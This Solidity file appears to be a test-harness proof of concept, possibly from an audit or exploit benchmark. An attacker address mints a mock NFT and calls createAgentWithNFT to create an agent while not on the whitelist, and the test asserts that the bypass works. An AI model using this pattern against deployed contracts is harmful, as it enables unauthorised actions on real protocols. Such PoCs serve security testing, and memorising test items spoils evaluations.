// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            proposal,
            address(0),
            url,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory depIds) = blueprint.getProjectInfo(pid);
        assertEq(depIds.length, 1, "agent not created");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker whitelisted");
    }
}
